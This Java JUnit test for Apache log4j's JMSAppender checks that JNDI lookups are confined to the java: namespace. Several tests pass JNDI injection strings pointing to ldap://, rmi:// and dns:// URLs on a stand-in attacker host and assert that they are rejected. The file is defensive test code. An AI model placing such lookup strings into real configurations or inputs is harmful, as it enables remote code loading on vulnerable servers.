/*
 * Licensed to the Apache Software Foundation (ASF) under one or more
 * contributor license agreements.  See the NOTICE file distributed with
 * this work for additional information regarding copyright ownership.
 * The ASF licenses this file to You under the Apache License, Version 2.0
 * (the "License"); you may not use this file except in compliance with
 * the License.  You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package org.apache.log4j.net;

import junit.framework.TestCase;
import org.apache.log4j.VectorErrorHandler;

import javax.naming.InitialContext;
import javax.naming.NamingException;
import java.util.Vector;

/**
 * Tests that JMSAppender only performs JNDI lookups in the java: namespace,
 * so that TopicBindingName and TopicConnectionFactoryBindingName cannot be
 * used to reach remote (ldap:, rmi:, ...) JNDI providers.
 */
public class JMSAppenderTest extends TestCase {

  /**
   * Context that records requested names instead of resolving them.
   */
  private static final class RecordingContext extends InitialContext {
    private final Vector names = new Vector();

    public RecordingContext() throws NamingException {
      super(true);
    }

    public Object lookup(final String name) {
      names.addElement(name);
      return name;
    }

    public int lookupCount() {
      return names.size();
    }
  }

  public JMSAppenderTest(final String name) {
    super(name);
  }

  private static void assertRejected(final String name) throws NamingException {
    JMSAppender appender = new JMSAppender();
    RecordingContext ctx = new RecordingContext();
    try {
      appender.lookup(ctx, name);
      fail("JNDI lookup of [" + name + "] must be rejected");
    } catch (NamingException e) {
      assertTrue(e.getMessage(), e.getMessage().startsWith(JNDIUtil.RESTRICTION_MSG));
    }
    assertEquals("no lookup may reach the context", 0, ctx.lookupCount());
  }

  public void testLookupRejectsLdapTopicConnectionFactoryBindingName() throws NamingException {
    assertRejected("ldap://attacker.example.com:1389/Exploit");
  }

  public void testLookupRejectsRmiTopicBindingName() throws NamingException {
    assertRejected("rmi://attacker.example.com:1099/Exploit");
  }

  public void testLookupRejectsDnsName() throws NamingException {
    assertRejected("dns://attacker.example.com/Exploit");
  }

  public void testLookupAllowsJavaNamespace() throws NamingException {
    JMSAppender appender = new JMSAppender();
    RecordingContext ctx = new RecordingContext();
    String name = "java:comp/env/jms/TopicConnectionFactory";
    assertEquals(name, appender.lookup(ctx, name));
    assertEquals(1, ctx.lookupCount());
  }

  public void testActivateOptionsRejectsRemoteBindingNames() {
    JMSAppender appender = new JMSAppender();
    VectorErrorHandler errorHandler = new VectorErrorHandler();
    appender.setErrorHandler(errorHandler);
    appender.setTopicConnectionFactoryBindingName("ldap://127.0.0.1:1/Exploit");
    appender.setTopicBindingName("rmi://127.0.0.1:1/Exploit");
    appender.activateOptions();

    assertEquals(1, errorHandler.size());
    Exception e = errorHandler.getException(0);
    assertTrue(String.valueOf(e), e instanceof NamingException);
    assertTrue(e.getMessage(), e.getMessage().startsWith(JNDIUtil.RESTRICTION_MSG));
  }
}
